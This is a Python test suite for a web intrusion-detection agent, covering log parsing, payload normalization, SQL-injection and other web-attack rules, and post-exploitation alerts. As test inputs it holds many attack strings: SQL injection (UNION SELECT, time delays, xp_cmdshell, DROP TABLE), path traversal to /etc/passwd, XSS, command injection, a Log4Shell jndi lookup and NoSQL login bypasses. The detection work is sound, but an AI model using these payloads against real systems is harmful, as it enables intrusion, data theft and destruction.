import json
import os
import tempfile
import threading
import unittest
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from unittest import mock

from agent import web_sensor
from agent.rules_engine import RulesEngine
from agent.web_inspect import build_event, decode, normalize
from agent.web_log_monitor import LogParser, _Tail, discover, parse_combined, parse_json

RULES = Path(__file__).resolve().parent.parent / "config" / "rules.yaml"

SQLI_RULES = {"WLF-5001", "WLF-5002", "WLF-5003", "WLF-5004", "WLF-5005"}


def engine(allowlist=None):
    return RulesEngine(RULES, allowlist=allowlist, platform_name="linux")


def web(url, body="", method="GET", status=200, ua="Mozilla/5.0", ip="203.0.113.7"):
    return build_event(source="test", client_ip=ip, method=method, url=url, status=status,
                       user_agent=ua, body=body)


def fired(event, eng=None):
    return {a["rule_id"] for a in (eng or engine()).evaluate(event)}


class NormalizationTests(unittest.TestCase):
    def test_double_url_encoding(self):
        self.assertEqual(decode("1%2527%2520or%25201%253D1"), "1' or 1=1")

    def test_apache_hex_escape(self):
        self.assertEqual(decode("id=1\\x27 or 1=1"), "id=1' or 1=1")

    def test_sql_comments_removed(self):
        self.assertEqual(normalize("1/**/UNION/**/SELECT"), "1 union select")
        self.assertEqual(normalize("/*!50000UNION*/ /*!50000SELECT*/"), "union select")

    def test_body_is_part_of_payload(self):
        event = web("/login", body="user=admin%27--&pass=x", method="POST")
        self.assertIn("admin'--", event["payload"])
        self.assertTrue(event["suspicious"])

    def test_normal_request_not_suspicious(self):
        self.assertFalse(web("/products?id=42&sort=price")["suspicious"])

    def test_error_status_is_suspicious(self):
        self.assertTrue(web("/x", status=500)["suspicious"])


class ParserTests(unittest.TestCase):
    def test_combined(self):
        line = ('198.51.100.4 - - [10/Dec/2026:10:00:00 +0000] "GET /item.php?id=1%27%20OR%20%271%27=%271 HTTP/1.1" '
                '200 512 "-" "sqlmap/1.8#stable (https://sqlmap.org)"')
        event = parse_combined(line)
        self.assertEqual(event["client_ip"], "198.51.100.4")
        self.assertEqual(event["method"], "GET")
        self.assertEqual(event["path"], "/item.php")
        self.assertEqual(event["status"], 200)
        self.assertIn("sqlmap", event["user_agent"])
        self.assertIn("' or '1'='1", event["payload"])

    def test_common_without_agent(self):
        event = parse_combined('10.0.0.1 - bob [10/Dec/2026:10:00:00 +0000] "POST /login HTTP/1.0" 401 0')
        self.assertEqual((event["method"], event["path"], event["status"]), ("POST", "/login", 401))

    def test_escaped_quote_in_request(self):
        event = parse_combined('10.0.0.1 - - [10/Dec/2026:10:00:00 +0000] "GET /?q=\\"x\\" HTTP/1.1" 200 1 "-" "ua"')
        self.assertEqual(event["url"], '/?q="x"')

    def test_malformed_request_line(self):
        event = parse_combined('10.0.0.1 - - [10/Dec/2026:10:00:00 +0000] "\' or 1=1--" 400 0 "-" "-"')
        self.assertEqual(event["method"], "")
        self.assertIn("' or 1=1--", event["payload"])

    def test_json_line(self):
        line = json.dumps({"remote_addr": "10.1.1.1", "request": "POST /api/login HTTP/1.1", "status": "200",
                           "http_user_agent": "curl/8", "request_body": '{"user":{"$ne":null}}'})
        event = parse_json(line)
        self.assertEqual((event["client_ip"], event["method"], event["path"]), ("10.1.1.1", "POST", "/api/login"))
        self.assertIn('"$ne"', event["payload"])

    def test_json_body_object(self):
        event = parse_json(json.dumps({"ip": "1.2.3.4", "method": "POST", "uri": "/x", "body": {"a": "' or 1=1--"}}))
        self.assertIn("' or 1=1--", event["payload"])

    def test_iis_w3c(self):
        parser = LogParser("u_ex261210.log")
        self.assertIsNone(parser.parse("#Software: Microsoft Internet Information Services 10.0"))
        parser.parse("#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username c-ip "
                     "cs(User-Agent) cs(Referer) sc-status sc-substatus sc-win32-status time-taken")
        event = parser.parse("2026-12-10 10:00:00 10.0.0.5 GET /default.aspx id=1;WAITFOR+DELAY+'0:0:5'-- 80 - "
                             "192.0.2.10 Mozilla/5.0+(Windows) - 500 0 0 5012")
        self.assertEqual(event["client_ip"], "192.0.2.10")
        self.assertEqual(event["status"], 500)
        self.assertEqual(event["user_agent"], "Mozilla/5.0 (Windows)")
        self.assertEqual(event["duration_ms"], 5012)
        self.assertIn("waitfor delay '0:0:5'", event["payload"])

    def test_garbage_ignored(self):
        self.assertIsNone(LogParser().parse("esto no es un log"))
        self.assertIsNone(LogParser().parse(""))


class TailTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.path = os.path.join(self.tmp.name, "access.log")

    def tearDown(self):
        self.tmp.cleanup()

    def write(self, text, mode="a"):
        with open(self.path, mode, encoding="utf-8", newline="") as handle:
            handle.write(text)

    def test_starts_at_end_and_follows(self):
        self.write("old line\n", "w")
        tail = _Tail(self.path, from_start=False)
        self.assertEqual(tail.read_lines(), [])
        self.write("new 1\nnew 2\n")
        self.assertEqual(tail.read_lines(), ["new 1", "new 2"])
        tail.close()

    def test_partial_line_waits_for_newline(self):
        self.write("", "w")
        tail = _Tail(self.path, from_start=False)
        tail.read_lines()
        self.write("half")
        self.assertEqual(tail.read_lines(), [])
        self.write(" line\n")
        self.assertEqual(tail.read_lines(), ["half line"])
        tail.close()

    def test_truncation_restarts(self):
        self.write("a long first line that is longer\n", "w")
        tail = _Tail(self.path, from_start=True)
        self.assertEqual(tail.read_lines(), ["a long first line that is longer"])
        self.write("new\n", "w")  # copytruncate de logrotate: mismo archivo, mas corto
        self.assertEqual(tail.read_lines(), ["new"])
        tail.close()

    def test_new_file_read_from_start(self):
        self.write("line 1\n", "w")
        tail = _Tail(self.path, from_start=True)
        self.assertEqual(tail.read_lines(), ["line 1"])
        tail.close()

    def test_iis_header_learned_when_starting_at_end(self):
        self.write("#Fields: cs-method cs-uri-stem c-ip sc-status\nGET /old 1.1.1.1 200\n", "w")
        tail = _Tail(self.path, from_start=False)
        tail.read_lines()
        self.write("GET /new 2.2.2.2 404\n")
        event = tail.parser.parse(tail.read_lines()[0])
        self.assertEqual((event["path"], event["client_ip"], event["status"]), ("/new", "2.2.2.2", 404))
        tail.close()

    def test_discover_extra_paths(self):
        self.write("", "w")
        found = discover({"paths": [], "extra_paths": [os.path.join(self.tmp.name, "*.log")]})
        self.assertEqual([os.path.normcase(p) for p in found], [os.path.normcase(self.path)])


class SqlInjectionRuleTests(unittest.TestCase):
    ATTACKS = {
        "/item.php?id=1' OR '1'='1": "WLF-5002",
        "/item.php?id=1%27%20OR%201=1--%20-": "WLF-5002",
        "/item.php?id=1%2527%2520or%25201%253D1": "WLF-5002",
        "/p?id=1 or true": "WLF-5002",
        '/p?q=") or ("a"="a': "WLF-5002",
        "/p?id=-1 UNION ALL SELECT NULL,user(),version()--": "WLF-5001",
        "/p?id=1/**/UNION/**/SELECT/**/1,2,3": "WLF-5001",
        "/p?id=1 /*!50000UNION*/ /*!50000SELECT*/ 1,2": "WLF-5001",
        "/p?id=1 AND SLEEP(5)": "WLF-5003",
        "/p?id=1';WAITFOR DELAY '0:0:5'--": "WLF-5003",
        "/p?id=1 AND EXTRACTVALUE(1,CONCAT(0x5c,@@version))": "WLF-5004",
        "/p?id=1 ORDER BY 5--": "WLF-5004",
        "/p?id=1 AND 1=(SELECT COUNT(*) FROM information_schema.tables)": "WLF-5004",
        "/p?id=1; DROP TABLE users--": "WLF-5005",
        "/p?id=1;EXEC xp_cmdshell 'whoami'": "WLF-5005",
        "/p?id=1 UNION SELECT 1 INTO OUTFILE '/var/www/s.php'": "WLF-5005",
    }

    BENIGN = [
        "/", "/products?id=42&sort=price", "/search?q=rock+and+roll", "/search?q=o%27reilly+books",
        "/blog/how-to-select-a-union-rep", "/api/users?filter=name%3Djohn",
        "/search?q=it%27s+a+good+day+and+1+more", "/docs/select-or-insert",
        "/search?q=%22best%22+and+%22worst%22", "/search?q=Union+Station+select+tours",
        "/a?b=1;jsessionid=ABC", "/cart?items=1|2|3", "/search?q=sleep+tips", "/wiki/Order_by_1",
        "/search?q=--help",
    ]

    def test_attacks_detected(self):
        for url, rule in self.ATTACKS.items():
            with self.subTest(url=url):
                self.assertIn(rule, fired(web(url)))

    def test_benign_requests_clean(self):
        eng = engine()
        for url in self.BENIGN:
            with self.subTest(url=url):
                self.assertEqual(fired(web(url), eng), set())

    def test_login_bypass_in_post_body(self):
        event = web("/login", body="username=admin%27+or+%271%27%3D%271&password=x", method="POST")
        self.assertIn("WLF-5002", fired(event))
        event = web("/login", body="username=admin'--&password=x", method="POST")
        self.assertIn("WLF-5002", fired(event))

    def test_sqlmap_user_agent(self):
        self.assertIn("WLF-5006", fired(web("/p?id=1", ua="sqlmap/1.8#stable (https://sqlmap.org)")))

    def test_campaign_threshold(self):
        eng = engine()
        alerts = set()
        for i in range(8):
            alerts |= fired(web(f"/p?id={i}' OR '1'='1"), eng)
        self.assertIn("WLF-5008", alerts)

    def test_campaign_is_per_client(self):
        eng = engine()
        alerts = set()
        for i in range(8):
            alerts |= fired(web(f"/p?id={i}' OR '1'='1", ip=f"198.51.100.{i}"), eng)
        self.assertNotIn("WLF-5008", alerts)

    def test_server_errors_after_injection(self):
        eng = engine()
        alerts = set()
        for i in range(3):
            alerts |= fired(web(f"/p?id={i}'", status=500), eng)
        self.assertIn("WLF-5009", alerts)

    def test_server_errors_without_payload_ignored(self):
        eng = engine()
        alerts = set()
        for i in range(5):
            alerts |= fired(web(f"/p?id={i}", status=500), eng)
        self.assertNotIn("WLF-5009", alerts)

    def test_one_alert_per_technique_per_path(self):
        eng = engine()
        first = eng.evaluate(web("/p?id=1' OR '1'='1"))
        second = eng.evaluate(web("/p?id=2' OR '2'='2"))
        self.assertIn("WLF-5002", {a["rule_id"] for a in first})
        self.assertNotIn("WLF-5002", {a["rule_id"] for a in second})

    def test_message_names_attacker(self):
        alert = [a for a in engine().evaluate(web("/p?id=1 UNION SELECT 1,2")) if a["rule_id"] == "WLF-5001"][0]
        self.assertIn("203.0.113.7", alert["message"])
        self.assertIn("/p", alert["message"])


class OtherWebRuleTests(unittest.TestCase):
    CASES = {
        "/download?file=../../../../etc/passwd": "WLF-5010",
        "/index.php?page=php://filter/convert.base64-encode/resource=index": "WLF-5010",
        "/q?s=<script>alert(1)</script>": "WLF-5011",
        "/q?s=%3Cimg%20src=x%20onerror=alert(1)%3E": "WLF-5011",
        "/ping?ip=127.0.0.1;whoami": "WLF-5012",
        "/ping?ip=127.0.0.1|cat /etc/passwd": "WLF-5012",
        "/x?a=${jndi:ldap://evil/a}": "WLF-5012",
        "/uploads/shell.php?cmd=id": "WLF-5016",
        "/.env": "WLF-5017",
        "/.git/config": "WLF-5017",
        "/backup.sql": "WLF-5017",
    }

    def test_cases(self):
        for url, rule in self.CASES.items():
            with self.subTest(url=url):
                self.assertIn(rule, fired(web(url)))

    def test_nosql_injection(self):
        body = '{"username":{"$ne":null},"password":{"$ne":null}}'
        self.assertIn("WLF-5013", fired(web("/api/login", body=body, method="POST")))
        self.assertIn("WLF-5013", fired(web("/login?user[$ne]=a&pass[$ne]=b")))

    def test_scanner_user_agent(self):
        self.assertIn("WLF-5007", fired(web("/", ua="Mozilla/5.00 (Nikto/2.5.0)")))

    def test_webshell_404_ignored(self):
        self.assertNotIn("WLF-5016", fired(web("/uploads/shell.php", status=404)))

    def test_login_bruteforce(self):
        eng = engine()
        alerts = set()
        for _ in range(15):
            alerts |= fired(web("/login", body="user=a&pass=b", method="POST", status=401), eng)
        self.assertIn("WLF-5014", alerts)

    def test_path_enumeration_counts_distinct_paths(self):
        eng = engine()
        alerts = set()
        for _ in range(40):
            alerts |= fired(web("/same-missing-page", status=404), eng)
        self.assertNotIn("WLF-5015", alerts)
        for i in range(25):
            alerts |= fired(web(f"/admin{i}", status=404), eng)
        self.assertIn("WLF-5015", alerts)


class AllowlistTests(unittest.TestCase):
    def test_client_ip_cidr(self):
        eng = engine({"client_ips": ["203.0.113.0/24"]})
        self.assertEqual(fired(web("/p?id=1 UNION SELECT 1"), eng), set())
        self.assertIn("WLF-5001", fired(web("/p?id=1 UNION SELECT 1", ip="198.51.100.1"), eng))

    def test_invalid_entry_ignored(self):
        eng = engine({"client_ips": ["no-es-una-ip"]})
        self.assertIn("WLF-5001", fired(web("/p?id=1 UNION SELECT 1"), eng))


class PostExploitationRuleTests(unittest.TestCase):
    def proc(self, name, parent, cmdline):
        return {"type": "process_start", "name": name, "parent_name": parent, "cmdline": cmdline,
                "target": f"/usr/bin/{name}", "exe": f"/usr/bin/{name}", "username": "mysql", "pid": 7}

    def test_database_spawning_shell(self):
        self.assertIn("WLF-5101", fired(self.proc("sh", "mysqld", "sh -c whoami")))
        self.assertIn("WLF-5101", fired(self.proc("cmd", "sqlservr", "cmd /c whoami")))

    def test_postgres_archive_command_allowed(self):
        self.assertNotIn("WLF-5101", fired(self.proc("sh", "postgres", "sh -c test ! -f /a && cp x /a # archive_command")))

    def test_script_created_in_web_root(self):
        event = {"type": "file_event", "action": "created", "path": "/var/www/html/uploads/x.php",
                 "filename": "x.php", "directory": "/var/www/html/uploads", "extension": ".php"}
        self.assertIn("WLF-5102", fired(event))
        event = dict(event, path="c:/xampp/htdocs/s.aspx", extension=".aspx")
        self.assertIn("WLF-5102", fired(event))

    def test_html_in_web_root_ignored(self):
        event = {"type": "file_event", "action": "created", "path": "/var/www/html/index.html",
                 "filename": "index.html", "directory": "/var/www/html", "extension": ".html"}
        self.assertNotIn("WLF-5102", fired(event))


class SensorTests(unittest.TestCase):
    def test_proxy_forwards_and_logs_body(self):
        class Upstream(BaseHTTPRequestHandler):
            def log_message(self, *_):
                pass

            def do_POST(self):
                length = int(self.headers.get("Content-Length") or 0)
                self.rfile.read(length)
                payload = b"error en la consulta"
                self.send_response(500)
                self.send_header("Content-Length", str(len(payload)))
                self.end_headers()
                self.wfile.write(payload)

        upstream = ThreadingHTTPServer(("127.0.0.1", 0), Upstream)
        threading.Thread(target=upstream.serve_forever, daemon=True).start()
        with tempfile.TemporaryDirectory() as tmp:
            log_path = Path(tmp) / "web_sensor.log"
            writer = web_sensor._Writer(log_path)
            handler = web_sensor.make_handler(f"http://127.0.0.1:{upstream.server_address[1]}", writer, 5)
            sensor = ThreadingHTTPServer(("127.0.0.1", 0), handler)
            threading.Thread(target=sensor.serve_forever, daemon=True).start()
            try:
                request = urllib.request.Request(
                    f"http://127.0.0.1:{sensor.server_address[1]}/login",
                    data=b"usuario=admin%27--&clave=x",
                    headers={"Content-Type": "application/x-www-form-urlencoded"},
                )
                with self.assertRaises(urllib.error.HTTPError) as ctx:
                    urllib.request.urlopen(request, timeout=5)
                self.assertEqual(ctx.exception.code, 500)
                self.assertEqual(ctx.exception.read(), b"error en la consulta")
            finally:
                sensor.shutdown()
                sensor.server_close()
                upstream.shutdown()
                upstream.server_close()
            record = json.loads(log_path.read_text(encoding="utf-8").strip())
            self.assertEqual(record["method"], "POST")
            self.assertEqual(record["status"], 500)
            self.assertIn("admin%27--", record["body"])
            event = LogParser(str(log_path)).parse(json.dumps(record))
            self.assertEqual(event["source"], "wolffy_sensor")
            self.assertIn("WLF-5002", fired(event))

    def test_binary_body_not_logged(self):
        self.assertEqual(web_sensor._loggable_body(b"\x00\x01", "image/png"), "<2 bytes image/png>")


class AgentForwardingTests(unittest.TestCase):
    def test_normal_requests_evaluated_but_not_forwarded(self):
        from agent.agent import Agent
        agent = Agent.__new__(Agent)
        agent.engine = engine()
        agent.forward = {"web_request"}
        agent.max_per_minute = 100
        agent.dropped = 0
        saved = []
        agent.buffer = mock.Mock(save=saved.append)
        agent.stop_event = threading.Event()
        import queue
        agent.queue = queue.Queue()
        normal = web("/products?id=1")
        normal["_local_only"] = True
        attack = web("/p?id=1 UNION SELECT 1,2")
        for event in (normal, attack):
            event["timestamp"] = "2026-12-10T10:00:00+00:00"
            agent.queue.put(event)
        agent.stop_event.set()
        agent._processor()
        types = [(e["type"], e.get("path")) for e in saved]
        self.assertIn(("web_request", "/p"), types)
        self.assertNotIn(("web_request", "/products"), types)
        self.assertIn("alert", [t for t, _ in types])
        self.assertTrue(all("_local_only" not in e for e in saved))


if __name__ == "__main__":
    unittest.main()
